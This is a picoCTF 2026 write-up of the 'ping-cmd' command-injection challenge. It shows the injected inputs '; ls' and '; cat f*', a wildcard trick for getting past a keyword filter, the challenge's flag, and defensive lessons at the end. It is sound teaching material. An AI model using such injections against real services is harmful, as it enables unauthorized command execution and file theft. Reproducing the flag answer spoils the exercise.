# ping-cmd

## Overview

This is an easy **General Skills** challenge from **picoCTF 2026**, made by *Yahaya Meddy*.

You connect to a small server that asks for an IP address to ping. It says it only allows `8.8.8.8`, but it builds a shell command from your input. This is a classic **command injection** lesson.

> **Scope note:** this write-up documents an authorized CTF exercise on the provided instance. The goal is to learn why input must never be pasted into a shell command, and how to defend against it.

## Goal

Understand why user input in a shell command is dangerous, and read the flag from the challenge instance.

## Tools Used

| Tool | What it does |
| --- | --- |
| A browser | Launches the instance and shows the address. |
| `nc` or a small Python socket script | Connects to the service. |

## Important Concepts

- **Shell command:** a line like `ping -c 1 <address>`.
- **Command separator:** in a shell, `;` ends one command and starts the next.
- **Command injection:** when user input becomes part of a command, the user can add their own commands.
- **Input validation:** checking input against a strict rule, for example "must be an IPv4 address".

## Step-by-Step Explanation

First, open the challenge page on CyLab Academy:

![The ping-cmd challenge page](images/challenge-overview.png)

### Step 1: Launch the instance

Click **Launch Instance** on the challenge page. The page shows something like:

```text
nc chatelaine.cylabacademy.net 35856
```

### Step 2: Connect and look around

```bash
nc chatelaine.cylabacademy.net 35856
```

```text
Enter an IP address to ping! (We have tight security because we only allow '8.8.8.8'):
```

### Step 3: Test the separator

Send:

```text
; ls
```

The server runs something like `ping -c 1 ; ls`. The `ping` part fails or finishes, and then `ls` runs:

```text
flag.txt
script.sh
```

### Step 4: Read the flag

The server filters the word `flag`, so `cat flag.txt` returns nothing. The shell wildcard `f*` avoids the filter:

```text
; cat f*
```

```text
academy{p1nG_c0mm@nd_3xpL0it_su33essFuL_27ec3241}
```

The `*` is expanded by the shell to the matching filename.

## Result

```text
academy{p1nG_c0mm@nd_3xpL0it_su33essFuL_27ec3241}
```

## What We Learned

- Never pass user input to a shell. Use argument lists / safe APIs instead.
- Blacklisting one word (`flag`) is not protection: wildcards, encodings, and other commands get around it.
- In Python, prefer `subprocess.run(["ping", "-c", "1", address])` with a validated address, not `os.system("ping " + address)`.
- Defensive layers: validate the input as a real IP address, drop privileges, and run the service in a sandbox.
